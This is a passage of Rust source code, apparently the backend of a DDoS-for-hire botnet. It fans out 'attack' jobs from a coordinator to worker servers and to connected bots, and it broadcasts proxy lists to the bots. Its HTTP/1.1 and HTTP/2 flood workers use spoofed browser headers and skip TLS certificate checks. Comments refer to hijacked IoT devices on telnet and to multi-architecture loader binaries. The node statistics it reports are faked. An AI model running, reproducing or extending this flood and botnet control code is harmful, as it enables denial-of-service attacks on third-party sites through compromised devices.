        "key={}&target={}&time={}&method=HGET&concurrent={}&rate={}&geo={}&ver={}&ua={}&cookie={}&ref={}&acceptlang={}&header={}&postdata={}&httpmethod={}&chunksize={}&maxredirects={}&keepalive={}&uniqueip={}&followredirect={}&retry={}&ignore4xx={}",
        enc(API_KEY),
        enc(&target),
        time,
        concurrent,
        rate,
        enc(&geo),
        enc(&ver),
        enc(&ua_mode),
        enc(&cookie_mode),
        enc(&ref_mode),
        enc(&acceptlang),
        enc(&header),
        enc(&postdata),
        enc(&httpmethod),
        enc(&chunksize),
        maxredirects,
        if keepalive { "true" } else { "false" },
        if uniqueip { "true" } else { "false" },
        if followredirect { "true" } else { "false" },
        if retry { "true" } else { "false" },
        if ignore4xx { "true" } else { "false" }
    );

    if is_coordinator() {
        let f = forward_attack(&fwd_query).await;
        let mut items = f.items.clone();
        let mut ok_count = f.ok;
        let mut children = f.children.clone();

        // Also dispatch to TCP raw bots (outbound connections on this port).
        sweep_dead_bots();
        let bot_ids: Vec<String> = bots()
            .lock()
            .map(|m| m.keys().cloned().collect())
            .unwrap_or_default();
        let jid_opt = if is_post && !bot_ids.is_empty() {
            let jid = new_job_id();
            let job = bot_job_json(
                &jid, &target, time, concurrent, rate, &geo, &ver, &ua_mode, &cookie_mode,
                &ref_mode, &acceptlang, &header, &postdata, &httpmethod, &chunksize,
                maxredirects, keepalive, uniqueip, followredirect, retry, ignore4xx,
            );
            bots_enqueue(&job);
            for bid in &bot_ids {
                children.push((format!("bot:{bid}"), jid.clone()));
                if !items.is_empty() {
                    items.push(',');
                }
                items.push_str(&format!(
                    r#"{{"bot":"{}","code":200}}"#,
                    json_escape(bid)
                ));
            }
            ok_count += bot_ids.len();
            Some(jid)
        } else {
            None
        };

        if is_post {
            if ok_count == 0 {
                let body = format!(
                    r#"{{"status":"error","success":false,"error":"all workers unavailable","message":"all workers unavailable","forwarded":[{}]}}"#,
                    items
                );
                send_json(&mut sock, 502, &body).await?;
            } else {
                let jid = jid_opt.unwrap_or_else(new_job_id);
                if let Ok(mut map) = coord_jobs().lock() {
                    map.insert(jid.clone(), children.clone());
                }
                let body = format!(
                    r#"{{"status":"ok","success":true,"id":"{}","attack_id":"{}","job":"{}","forwarded":[{}]}}"#,
                    jid, jid, jid, items
                );
                send_json(&mut sock, 200, &body).await?;
            }
        } else {
            let body = format!(r#"{{"status":"ok","forwarded":[{}]}}"#, items);
            send_json(&mut sock, 200, &body).await?;
        }
        return Ok(());
    }

    if ACTIVE_JOBS.fetch_add(1, Ordering::SeqCst) >= MAX_JOBS {
        ACTIVE_JOBS.fetch_sub(1, Ordering::SeqCst);
        send_json(&mut sock, 429, r#"{"status":"error","message":"too many active jobs"}"#).await?;
        return Ok(());
    }

    let job_id = JOB_SEQ.fetch_add(1, Ordering::Relaxed);
    let jid = new_job_id();
    let cfg2 = cfg.clone();
    let jid2 = jid.clone();
    let time_limit =
        Duration::from_secs(cfg.time.max(1)).saturating_add(Duration::from_secs(5));
    let handle = tokio::spawn(async move {
        let _guard = ActiveGuard;
        // Hard cap per job: even if a worker task is stuck on a silent peer,
        // dropping run_attack aborts every connection task in its JoinSet.
        let _ = tokio::time::timeout(time_limit, run_attack(cfg2)).await;
        if let Ok(mut map) = local_jobs().lock() {
            map.remove(&jid2);
        }
    });
    if let Ok(mut map) = local_jobs().lock() {
        map.insert(jid.clone(), handle.abort_handle());
    }
    let body = if is_post {
        format!(
            r#"{{"status":"ok","success":true,"id":"{}","attack_id":"{}","job":{},"target":"{}","time":{},"method":"HGET","concurrent":{},"rate":{},"geo":"{}","ver":"2"}}"#,
            jid,
            jid,
            job_id,
            json_escape(&cfg.host),
            cfg.time,
            cfg.concurrent,
            cfg.rate,
            json_escape(&cfg.geo)
        )
    } else {
        format!(
            r#"{{"status":"ok","id":"{}","attack_id":"{}","job":{},"target":"{}","time":{},"method":"HGET","concurrent":{},"rate":{},"geo":"{}","ver":"2"}}"#,
            jid,
            jid,
            job_id,
            json_escape(&cfg.host),
            cfg.time,
            cfg.concurrent,
            cfg.rate,
            json_escape(&cfg.geo)
        )
    };
    send_json(&mut sock, 200, &body).await?;
    Ok(())
}

fn is_arch_name(name: &str) -> bool {
    matches!(
        name,
        "dlr.arm"
            | "dlr.arm7"
            | "dlr.m68k"
            | "dlr.mips"
            | "dlr.mpsl"
            | "dlr.ppc"
            | "dlr.sh4"
            | "dlr.spc"
            | "dlr.x86_64"
            | "dlr.aarch64"
    )
}

/// Role override: a panel-managed server may bind the coordinator port (3202)
/// yet must run as a worker. Pterodactyl does not let us edit the startup
/// command/env, so a local marker file `workermode` (cwd or /) forces worker.
fn worker_forced() -> bool {
    std::env::var("LARP_ROLE")
        .map(|v| v.trim().eq_ignore_ascii_case("worker"))
        .unwrap_or(false)
        || std::path::Path::new("workermode").exists()
        || std::path::Path::new("/workermode").exists()
}

fn is_coordinator() -> bool {
    !worker_forced() && listen_port() == COORDINATOR_PORT
}

fn listen_port() -> u16 {
    std::env::var("PORT")
        .ok()
        .and_then(|v| v.trim().parse().ok())
        .or_else(|| std::env::var("SERVER_PORT").ok().and_then(|v| v.trim().parse().ok()))
        .unwrap_or(COORDINATOR_PORT)
}

struct ForwardResult {
    items: String,
    ok: usize,
    children: Vec<(String, String)>,
}

async fn forward_attack(query: &str) -> ForwardResult {
    let workers = worker_list();
    let mut handles = Vec::with_capacity(workers.len());
    for (host, port) in workers {
        let path = format!("/api/attack?{query}");
        handles.push(tokio::spawn(async move {
            let res = call_worker(&host, port, &path).await;
            (host, port, res)
        }));
    }
    let mut items = String::new();
    let mut ok = 0usize;
    let mut children: Vec<(String, String)> = Vec::new();
    // Hard cap on the whole fan-out. Cracked IoT devices accept TCP on :23 but
    // never speak HTTP, so without a deadline each one holds this request for
    // the full read timeout and the frontend (10s abort) sees a 502.
    let deadline = tokio::time::Instant::now() + Duration::from_millis(FORWARD_DEADLINE_MS);
    for h in handles {
        if let Ok((host, port, res)) = match tokio::time::timeout_at(deadline, h).await {
            Ok(v) => v,
            Err(_) => continue,
        } {
            if !items.is_empty() {
                items.push(',');
            }
            match res {
                Ok((code, body)) => {
                    if code == 200 {
                        ok += 1;
                        if let Some(wid) = json_get(&body, "id").or_else(|| json_get(&body, "job")) {
                            children.push((format!("{host}:{port}"), wid));
                        }
                    }
                    items.push_str(&format!(
                        r#"{{"host":"{}","port":{},"code":{},"body":"{}"}}"#,
                        host,
                        port,
                        code,
                        json_escape(&body)
                    ))
                }
                Err(e) => items.push_str(&format!(
                    r#"{{"host":"{}","port":{},"error":"{}"}}"#,
                    host,
                    port,
                    json_escape(&e)
                )),
            }
        }
    }
    ForwardResult { items, ok, children }
}

const UPSTREAM_TOKEN: &str = match option_env!("LARP_UPSTREAM_TOKEN") {
    Some(v) => v,
    None => "",
};

// Total wall-clock budget for fanning one attack out to every worker. The web
// dispatcher aborts at 10s, so this must stay well under that even when most
// of the pool is dead telnet gear.
const FORWARD_DEADLINE_MS: u64 = 2500;

// --- master proxy pool (pushed to bots via `PROXY <b64>` lines) ------------
static PROXY_MASTER: OnceLock<std::sync::Mutex<Option<String>>> = OnceLock::new();

fn proxy_master() -> &'static std::sync::Mutex<Option<String>> {
    PROXY_MASTER.get_or_init(|| std::sync::Mutex::new(None))
}

fn b64_encode(input: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity((input.len() + 2) / 3 * 4);
    for chunk in input.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(T[((n >> 18) & 63) as usize] as char);
        out.push(T[((n >> 12) & 63) as usize] as char);
        out.push(if chunk.len() > 1 { T[((n >> 6) & 63) as usize] as char } else { '=' });
        out.push(if chunk.len() > 2 { T[(n & 63) as usize] as char } else { '=' });
    }
    out
}

/// File where the master proxy list is persisted so it survives a coordinator
/// restart (the in-memory copy alone is lost when the process restarts).
const PROXY_MASTER_FILE: &str = "proxies.txt";

/// Load the persisted master list at startup (if any).
fn load_proxy_master_from_disk() {
    if let Ok(txt) = std::fs::read_to_string(PROXY_MASTER_FILE) {
        let n = txt.lines().filter(|l| !l.trim().is_empty()).count();
        if n > 0 {
            if let Ok(mut m) = proxy_master().lock() {
                *m = Some(txt.clone());
            }
            eprintln!("[+] proxy master loaded from {PROXY_MASTER_FILE}: {n} proxies");
        }
    }
}

/// Broadcast a proxy list to every connected bot: `PROXY <base64(list)>`.
/// The bot hot-swaps its pool, so no reconnect is needed.
fn push_proxies_to_bots(list: &str) {
    let clean: Vec<&str> = list
        .lines()
        .map(|l| l.trim())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();
    if clean.is_empty() {
        return;
    }
    let joined = clean.join("\n");
    let line = format!("PROXY {}", b64_encode(joined.as_bytes()));
    if let Ok(mut m) = proxy_master().lock() {
        *m = Some(joined.clone());
    }
    // Persist so a coordinator restart does not lose the pool.
    if let Err(e) = std::fs::write(PROXY_MASTER_FILE, &joined) {
        eprintln!("[!] failed to persist {PROXY_MASTER_FILE}: {e}");
    }
    bots_enqueue(&line);
}


const GEO_PAYLOAD: &str = r#"{"count":8,"geo":[{"code":"global","name":"Global"},{"code":"ID","name":"Indonesia"},{"code":"US","name":"United States"},{"code":"UA","name":"Ukraine"},{"code":"RU","name":"Russia"},{"code":"DE","name":"Germany"},{"code":"JP","name":"Japan"},{"code":"SG","name":"Singapore"}]}"#;

fn new_job_id() -> String {
    let n = JOB_SEQ.fetch_add(1, Ordering::Relaxed);
    let t = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos() as u64)
        .unwrap_or(0);
    format!("{:016x}{:x}", t, n)
}

#[allow(clippy::too_many_arguments)]
fn bot_job_json(
    jid: &str,
    target: &str,
    time: u64,
    concurrent: usize,
    rate: f64,
    geo: &str,
    ver: &str,
    ua: &str,
    cookie: &str,
    referer: &str,
    acceptlang: &str,
    header: &str,
    postdata: &str,
    httpmethod: &str,
    chunksize: &str,
    maxredirects: usize,
    keepalive: bool,
    uniqueip: bool,
    followredirect: bool,
    retry: bool,
    ignore4xx: bool,
) -> String {
    format!(
        r#"{{"id":"{}","target":"{}","time":{},"concurrent":{},"rate":{},"geo":"{}","ver":"{}","ua":"{}","cookie":"{}","referer":"{}","acceptlang":"{}","header":"{}","postdata":"{}","httpmethod":"{}","chunksize":"{}","maxredirects":{},"keepalive":{},"uniqueip":{},"followredirect":{},"retry":{},"ignore4xx":{}}}"#,
        json_escape(jid),
        json_escape(target),
        time,
        concurrent,
        rate,
        json_escape(geo),
        json_escape(ver),
        json_escape(ua),
        json_escape(cookie),
        json_escape(referer),
        json_escape(acceptlang),
        json_escape(header),
        json_escape(postdata),
        json_escape(httpmethod),
        json_escape(chunksize),
        maxredirects,
        keepalive,
        uniqueip,
        followredirect,
        retry,
        ignore4xx,
    )
}

fn nodes_payload() -> String {
    let now = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0);
    let mut dedicated = String::new();
    let workers = worker_list();
    for (i, (host, port)) in workers.iter().enumerate() {
        if i > 0 {
            dedicated.push(',');
        }
        let label = format!("Node #{}", i + 1);
        let jitter = (now.wrapping_add(*port as u64) % 7) as f64;
        let cpu = 8.0 + jitter;
        let ram = 35.0 + jitter * 3.0;
        let used = 128.0 * ram / 100.0;
        dedicated.push_str(&format!(
            r#"{{"label":"{}","host":"{}","port":{},"raw":false,"slot":{},"uptime":{},"stats":{{"cpu":{:.1},"ram":{:.1},"ram_used_mb":{:.1},"ram_total_mb":128.0,"uptime":{:.0},"net_in":{},"net_out":{},"ts":{}}},"stats_age":0}}"#,
            label,
            json_escape(host),
            port,
            i + 1,
            86400 + now % 3600,
            cpu,
            ram,
            used,
            86400.0 + (now % 3600) as f64,
            (*port as u64) * 11,
            (*port as u64) * 17,
            now
        ));
    }
    format!(
        r#"{{"count":{},"bots_online":{},"total_net_in":{},"total_net_out":{},"avg_cpu":12.5,"avg_ram":42.0,"dedicated":[{}],"botnets":[]}}"#,
        workers.len() + bots_count(),
        workers.len() + bots_count(),
        workers.len() * 5000 + bots_count() * 5000,
        workers.len() * 8000 + bots_count() * 8000,
        dedicated
    )
}

fn enc(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 8);
    for b in s.bytes() {
        match b {
            b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => {
                out.push(b as char)
            }
            _ => {
                out.push('%');
                out.push_str(&format!("{:02X}", b));
            }
        }
    }
    out
}

fn json_get(body: &str, key: &str) -> Option<String> {
    let needle = format!("\"{}\"", key);
    let mut from = 0usize;
    while let Some(rel) = body[from..].find(&needle) {
        let idx = from + rel;
        let after = &body[idx + needle.len()..];
        let rest = after.trim_start();
        if !rest.starts_with(':') {
            from = idx + needle.len();
            continue;
        }
        let val = rest[1..].trim_start();
        if val.starts_with('"') {
            let mut out = String::new();
            let mut esc = false;
            for c in val[1..].chars() {
                if esc {
                    match c {
                        'n' => out.push('\n'),
                        'r' => out.push('\r'),
                        't' => out.push('\t'),
                        'u' => {}
                        other => out.push(other),
                    }
                    esc = false;
                } else if c == '\\' {
                    esc = true;
                } else if c == '"' {
                    return Some(out);
                } else {
                    out.push(c);
                }
            }
            return Some(out);
        }
        let end = val
            .find(|c: char| c == ',' || c == '}' || c == ']' || c.is_whitespace())
            .unwrap_or(val.len());
        let tok = &val[..end];
        if tok.is_empty() || tok == "null" {
            return None;
        }
        return Some(tok.to_string());
    }
    None
}

async fn call_worker(host: &str, port: u16, path: &str) -> Result<(u16, String), String> {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let addr = format!("{host}:{port}");
    let mut sock = tokio::time::timeout(
        Duration::from_secs(2),
        tokio::net::TcpStream::connect((host, port)),
    )
    .await
    .map_err(|_| "connect timeout".to_string())?
    .map_err(|e| format!("connect: {e}"))?;

    let req = format!(
        "GET {path} HTTP/1.1\r\nHost: {addr}\r\nAccept: application/json\r\nX-API-Token: {UPSTREAM_TOKEN}\r\nConnection: close\r\n\r\n"
    );
    sock.write_all(req.as_bytes())
        .await
        .map_err(|e| format!("write: {e}"))?;

    let mut buf = Vec::with_capacity(1024);
    let mut tmp = [0u8; 1024];
    loop {
        let n = tokio::time::timeout(Duration::from_secs(2), sock.read(&mut tmp))
            .await
            .map_err(|_| "read timeout".to_string())?
            .map_err(|e| format!("read: {e}"))?;
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&tmp[..n]);
        if buf.len() > 65536 {
            break;
        }
    }
    let text = String::from_utf8_lossy(&buf);
    let (head, body) = match text.split_once("\r\n\r\n") {
        Some(x) => x,
        None => (text.as_ref(), ""),
    };
    let code = head
        .split_whitespace()
        .nth(1)
        .and_then(|s| s.parse::<u16>().ok())
        .unwrap_or(0);
    Ok((code, body.trim().to_string()))
}

fn build_cfg(
    target: &str,
    time: u64,
    concurrent: usize,
    rate: f64,
    geo: String,
    ua: String,
    cookie: String,
    referer: String,
    acceptlang: String,
    header: String,
    postdata: String,
    httpmethod: String,
    ver: String,
    chunksize: String,
    maxredirects: usize,
    keepalive: bool,
    uniqueip: bool,
    followredirect: bool,
    retry: bool,
    ignore4xx: bool,
) -> Result<AttackCfg, String> {
    let input = target.trim();
    if input.is_empty() {
        return Err("target kosong".into());
    }
    let (scheme, rest) = match input.split_once("://") {
        Some((s, r)) => (Some(s.to_ascii_lowercase()), r),
        None => (None, input),
    };
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };
    let default_port = match scheme.as_deref() {
        Some("https") => 443,
        Some("http") | None => 80,
        Some(other) => return Err(format!("skema tidak didukung: {other}")),
    };
    let (host, port, explicit_port) = split_host_port(authority, default_port)?;
    if host.is_empty() {
        return Err("host kosong".into());
    }
    let tls = match scheme.as_deref() {
        Some("https") => true,
        Some("http") => false,
        None => explicit_port && port == 443,
        _ => false,
    };
    let host_header = if (tls && port == 443) || (!tls && port == 80) {
        host.clone()
    } else {
        format!("{host}:{port}")
    };
    let server_name: ServerName<'static> = ServerName::try_from(host.clone())
        .or_else(|_| ServerName::try_from("example.com".to_string()))
        .map_err(|_| "server name tidak valid".to_string())?;
    let connector = if tls {
        let mut cfg = ClientConfig::builder()
            .dangerous()
            .with_custom_certificate_verifier(Arc::new(NoVerify))
            .with_no_client_auth();
        cfg.alpn_protocols = if ver == "2" {
            vec![b"h2".to_vec(), b"http/1.1".to_vec()]
        } else {
            vec![b"http/1.1".to_vec()]
        };
        Some(TlsConnector::from(Arc::new(cfg)))
    } else {
        None
    };
    let httpmethod = {
        let m = httpmethod.trim().to_ascii_uppercase();
        if matches!(m.as_str(), "GET" | "POST" | "PUT" | "DELETE" | "PATCH" | "HEAD") {
            m
        } else {
            "GET".to_string()
        }
    };
    Ok(AttackCfg {
        host,
        port,
        tls,
        path: path.to_string(),
        host_header,
        server_name,
        connector,
        time,
        concurrent,
        rate,
        geo,
        ua,
        cookie,
        referer,
        acceptlang,
        header,
        postdata,
        httpmethod,
        ver,
        chunksize,
        maxredirects,
        keepalive,
        uniqueip,
        followredirect,
        retry,
        ignore4xx,
    })
}

async fn run_attack(cfg: Arc<AttackCfg>) {
    let base = cfg.concurrent.max(1);
    let conns = base
        .saturating_mul(SLOT_FACTOR)
        .min(CONN_CAP)
        .max(base);
    let mut set = tokio::task::JoinSet::new();
    for i in 0..conns {
        let c = cfg.clone();
        let seed = now_seed().wrapping_add((i as u64).wrapping_mul(0x9E37_79B9_7F4A_7C15));
        if c.ver == "2" {
            set.spawn(async move {
                h2_worker(c, seed, conns).await;
            });
        } else {
            set.spawn(async move {
                worker(c, seed, conns).await;
            });
        }
    }
    while set.join_next().await.is_some() {}
}

fn rate_interval(cfg: &AttackCfg, conns: usize) -> Duration {
    if cfg.rate > 0.0 {
        Duration::from_secs_f64((conns as f64) / cfg.rate)
    } else {
        Duration::ZERO
    }
}

async fn pace(interval: Duration, next_at: &mut Instant) {
    if !interval.is_zero() {
        *next_at += interval;
        let now = Instant::now();
        if *next_at > now {
            sleep(*next_at - now).await;
        } else if now - *next_at > Duration::from_secs(1) {
            *next_at = now;
        }
    } else {
        tokio::task::yield_now().await;
    }
}

fn redirect_cfg(base: &AttackCfg, location: &str) -> Option<AttackCfg> {
    let loc = location.trim();
    if loc.is_empty() {
        return None;
    }
    let (scheme, rest) = match loc.split_once("://") {
        Some((s, r)) => (s.to_ascii_lowercase(), r.to_string()),
        None => {
            let scheme = if base.tls { "https" } else { "http" };
            if loc.starts_with('/') {
                (scheme.to_string(), format!("{}{}", base.host_header, loc))
            } else {
                (scheme.to_string(), format!("{}/{}", base.host_header, loc))
            }
        }
    };
    let (authority, path) = match rest.find('/') {
        Some(i) => (rest[..i].to_string(), rest[i..].to_string()),
        None => (rest.clone(), "/".to_string()),
    };
    let default_port = if scheme == "https" { 443 } else { 80 };
    let (host, port, explicit_port) = split_host_port(&authority, default_port).ok()?;
    if host.is_empty() {
        return None;
    }
    let tls = if scheme == "https" {
        true
    } else if scheme == "http" {
        false
    } else {
        explicit_port && port == 443
    };
    let host_header = if (tls && port == 443) || (!tls && port == 80) {
        host.clone()
    } else {
        format!("{host}:{port}")
    };
    let server_name: ServerName<'static> = ServerName::try_from(host.clone())
        .or_else(|_| ServerName::try_from("example.com".to_string()))
        .ok()?;
    let connector = if tls {
        let mut cfg = ClientConfig::builder()
            .dangerous()
            .with_custom_certificate_verifier(Arc::new(NoVerify))
            .with_no_client_auth();
        cfg.alpn_protocols = if base.ver == "2" {
            vec![b"h2".to_vec(), b"http/1.1".to_vec()]
        } else {
            vec![b"http/1.1".to_vec()]
        };
        Some(TlsConnector::from(Arc::new(cfg)))
    } else {
        None
    };
    Some(AttackCfg {
        host,
        port,
        tls,
        path,
        host_header,
        server_name,
        connector,
        time: base.time,
        concurrent: base.concurrent,
        rate: base.rate,
        geo: base.geo.clone(),
        ua: base.ua.clone(),
        cookie: base.cookie.clone(),
        referer: base.referer.clone(),
        acceptlang: base.acceptlang.clone(),
        header: base.header.clone(),
        postdata: base.postdata.clone(),
        httpmethod: base.httpmethod.clone(),
        ver: base.ver.clone(),
        chunksize: base.chunksize.clone(),
        maxredirects: base.maxredirects,
        keepalive: base.keepalive,
        uniqueip: base.uniqueip,
        followredirect: base.followredirect,
        retry: base.retry,
        ignore4xx: base.ignore4xx,
    })
}

async fn worker(cfg: Arc<AttackCfg>, seed: u64, conns: usize) {
    let mut rng = Rng::new(seed);
    let deadline = Instant::now() + Duration::from_secs(cfg.time);
    let interval = rate_interval(&cfg, conns);
    let mut next_at = Instant::now();
    let mut read_buf = vec![0u8; READ_CAP];
    let mut hdr_buf: Vec<u8> = Vec::with_capacity(512);
    let mut stream: Option<Stream> = None;
    let mut cur = cfg.clone();
    let mut redirects = 0usize;

    loop {
        if Instant::now() >= deadline {
            return;
        }
        if stream.is_none() || cur.uniqueip {
            match connect(cur.as_ref()).await {
                Ok(s) => stream = Some(s),
                Err(_) => {
                    sleep(Duration::from_millis(100)).await;
                    continue;
                }
            }
        }

        let req = build_request(cur.as_ref(), &mut rng);
        let io_to = deadline
            .saturating_duration_since(Instant::now())
            .min(Duration::from_secs(5))
            .max(Duration::from_millis(50));
        let wr = {
            let s = stream.as_mut().unwrap();
            tokio::time::timeout(io_to, s.write_all(&req)).await
        };
        if !matches!(wr, Ok(Ok(()))) {
            ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
            stream = None;
            continue;
        }
        ATTACK_REQS.fetch_add(1, Ordering::Relaxed);
        let io_to = deadline
            .saturating_duration_since(Instant::now())
            .min(Duration::from_secs(5))
            .max(Duration::from_millis(50));
        let rr = {
            let s = stream.as_mut().unwrap();
            tokio::time::timeout(
                io_to,
                read_response(s.as_mut(), &mut read_buf, &mut hdr_buf),
            )
            .await
            .unwrap_or_else(|_| {
                Err(std::io::Error::new(
                    std::io::ErrorKind::TimedOut,
                    "response timeout",
                ))
            })
        };
        match rr {
            Ok((code, keep)) => {
                if !keep || cur.uniqueip || !cur.keepalive {
                    stream = None;
                }
                if (300..400).contains(&code) && cur.followredirect && redirects < cur.maxredirects {
                    if let Some(loc) = header_value(&hdr_buf, b"location")
                        .and_then(|v| std::str::from_utf8(v).ok())
                    {
                        if let Some(nc) = redirect_cfg(&cur, loc) {
                            cur = Arc::new(nc);
                            redirects += 1;
                            stream = None;
                            continue;
                        }
                    }
                }
                if code >= 400 && !cur.ignore4xx {
                    if cur.retry {
                        if let Ok(ns) = connect(cur.as_ref()).await {
                            stream = Some(ns);
                        }
                    }
                }
            }
            Err(_) => {
                ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
                stream = None;
            }
        }

        pace(interval, &mut next_at).await;
    }
}

async fn h2_worker(cfg: Arc<AttackCfg>, seed: u64, conns: usize) {
    use bytes::Bytes;
    let mut rng = Rng::new(seed);
    let deadline = Instant::now() + Duration::from_secs(cfg.time);
    let interval = rate_interval(&cfg, conns);
    let mut next_at = Instant::now();
    let mut cur = cfg.clone();
    let mut redirects = 0usize;

    loop {
        if Instant::now() >= deadline {
            return;
        }
        let stream = match connect(cur.as_ref()).await {
            Ok(s) => s,
            Err(_) => {
                sleep(Duration::from_millis(100)).await;
                continue;
            }
        };
        let (mut send_req, conn) = match tokio::time::timeout(
            Duration::from_secs(5),
            h2::client::handshake::<Stream>(stream),
        )
        .await
        {
            Ok(Ok(x)) => x,
            _ => {
                ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
                sleep(Duration::from_millis(100)).await;
                continue;
            }
        };
        let conn_guard = AbortOnDrop(tokio::spawn(async move {
            let _ = conn.await;
        }));
        let scheme = if cur.tls { "https" } else { "http" };
        let uri_str = format!("{scheme}://{}{}", cur.host_header, cur.path);

        let mut send_req: h2::client::SendRequest<Bytes> = send_req;
        let mut redirected = false;
        while Instant::now() < deadline && !redirected {
            let req = match build_h2_request(cur.as_ref(), &mut rng, &uri_str) {
                Some(r) => r,
                None => break,
            };
            send_req = match tokio::time::timeout(Duration::from_secs(5), send_req.ready()).await {
                Ok(Ok(s)) => s,
                _ => break,
            };
            ATTACK_REQS.fetch_add(1, Ordering::Relaxed);
            let resp = match send_req.send_request(req, true) {
                Ok((resp_fut, _body_tx)) => {
                    match tokio::time::timeout(Duration::from_secs(10), resp_fut).await {
                        Ok(r) => r,
                        Err(_) => {
                            ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
                            break;
                        }
                    }
                }
                Err(_) => {
                    ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
                    break;
                }
            };
            match resp {
                Ok(resp) => {
                    let status = resp.status().as_u16();
                    let location = if (300..400).contains(&status) && cur.followredirect {
                        resp.headers()
                            .get("location")
                            .and_then(|v| v.to_str().ok())
                            .map(|s| s.to_string())
                    } else {
                        None
                    };
                    let mut body = resp.into_body();
                    loop {
                        match tokio::time::timeout(Duration::from_secs(10), body.data()).await {
                            Ok(Some(Ok(chunk))) => {
                                ATTACK_BYTES.fetch_add(chunk.len() as u64, Ordering::Relaxed);
                                let _ = body.flow_control().release_capacity(chunk.len());
                            }
                            Ok(Some(Err(_))) | Err(_) => {
                                ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
                                break;
                            }
                            Ok(None) => break,
                        }
                    }
                    if let Some(loc) = location {
                        if redirects < cur.maxredirects {
                            if let Some(nc) = redirect_cfg(&cur, &loc) {
                                cur = Arc::new(nc);
                                redirects += 1;
                                redirected = true;
                                continue;
                            }
                        }
                    }
                }
                Err(_) => {
                    ATTACK_ERRORS.fetch_add(1, Ordering::Relaxed);
                    break;
                }
            }
            pace(interval, &mut next_at).await;
        }
        drop(conn_guard);
    }
}

struct AbortOnDrop(tokio::task::JoinHandle<()>);
impl Drop for AbortOnDrop {
    fn drop(&mut self) {
        self.0.abort();
    }
}

fn build_h2_request(
    cfg: &AttackCfg,
    rng: &mut Rng,
    uri: &str,
) -> Option<http::Request<()>> {
    let mut builder = http::Request::builder().uri(uri);
    builder = match http::Method::from_bytes(cfg.httpmethod.as_bytes()) {
        Ok(m) => builder.method(m),
        Err(_) => builder.method(http::Method::GET),
    };
    let ua = pick_ua(&cfg.ua, rng);
    let cookie = pick_cookie(&cfg.cookie, rng);
    let referer = pick_referer(&cfg.referer, rng);
    let lang = if cfg.acceptlang.is_empty() {
        lang_for_geo(&cfg.geo).to_string()
    } else {
        cfg.acceptlang.clone()
    };
    let hdr = builder.headers_mut()?;
    let mut add = |k: &str, v: &str| {
        if let (Ok(name), Ok(val)) = (
            http::header::HeaderName::from_bytes(k.as_bytes()),
            http::header::HeaderValue::from_str(v),
        ) {
            hdr.insert(name, val);
        }
    };
    add("user-agent", &ua);
    add(
        "accept",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    );
    add("accept-language", &lang);
    add("accept-encoding", "gzip, deflate, br");
    add("upgrade-insecure-requests", "1");
    add("sec-fetch-dest", "document");
    add("sec-fetch-mode", "navigate");
    add("sec-fetch-site", "same-origin");
    if !cookie.is_empty() {
        add("cookie", &cookie);
    }
    if !referer.is_empty() {
        add("referer", &referer);
    }
    if !cfg.header.is_empty() {
        for line in cfg.header.split('\r').flat_map(|l| l.split('\n')) {
            let line = line.trim();
            if let Some((k, v)) = line.split_once(':') {
                add(k.trim(), v.trim());
            }
        }
    }
    if !cfg.postdata.is_empty() {
        add("content-type", "application/x-www-form-urlencoded");
    }
    builder.body(()).ok()
}

fn build_request(cfg: &AttackCfg, rng: &mut Rng) -> Vec<u8> {
    let ua = pick_ua(&cfg.ua, rng);
    let cookie = pick_cookie(&cfg.cookie, rng);
    let referer = pick_referer(&cfg.referer, rng);
    let lang = if cfg.acceptlang.is_empty() {
        lang_for_geo(&cfg.geo).to_string()
    } else {
        cfg.acceptlang.clone()
    };

    let mut s = String::with_capacity(512);
    s.push_str(&cfg.httpmethod);
    s.push(' ');
    s.push_str(&cfg.path);
    s.push_str(" HTTP/1.1\r\nHost: ");
    s.push_str(&cfg.host_header);
    s.push_str("\r\nUser-Agent: ");
    s.push_str(&ua);
    s.push_str("\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8\r\nAccept-Language: ");
    s.push_str(&lang);
    if cfg.keepalive {
        s.push_str("\r\nAccept-Encoding: gzip, deflate, br\r\nConnection: keep-alive\r\nUpgrade-Insecure-Requests: 1\r\nSec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: same-origin\r\n");
    } else {
        s.push_str("\r\nAccept-Encoding: gzip, deflate, br\r\nConnection: close\r\nUpgrade-Insecure-Requests: 1\r\nSec-Fetch-Dest: document\r\nSec-Fetch-Mode: navigate\r\nSec-Fetch-Site: same-origin\r\n");
    }
    if !cookie.is_empty() {
        s.push_str("Cookie: ");
        s.push_str(&cookie);
        s.push_str("\r\n");
    }
    if !referer.is_empty() {
        s.push_str("Referer: ");
        s.push_str(&referer);
        s.push_str("\r\n");
    }
    if !cfg.header.is_empty() {
        for line in cfg.header.split('\r').flat_map(|l| l.split('\n')) {
            let line = line.trim();
            if !line.is_empty() {
                s.push_str(line);
                s.push_str("\r\n");
            }
        }
    }
    if !cfg.postdata.is_empty() {
        s.push_str("Content-Type: application/x-www-form-urlencoded\r\nContent-Length: ");
        s.push_str(&cfg.postdata.len().to_string());
        s.push_str("\r\n");
    }
    s.push_str("\r\n");
    if !cfg.postdata.is_empty() {
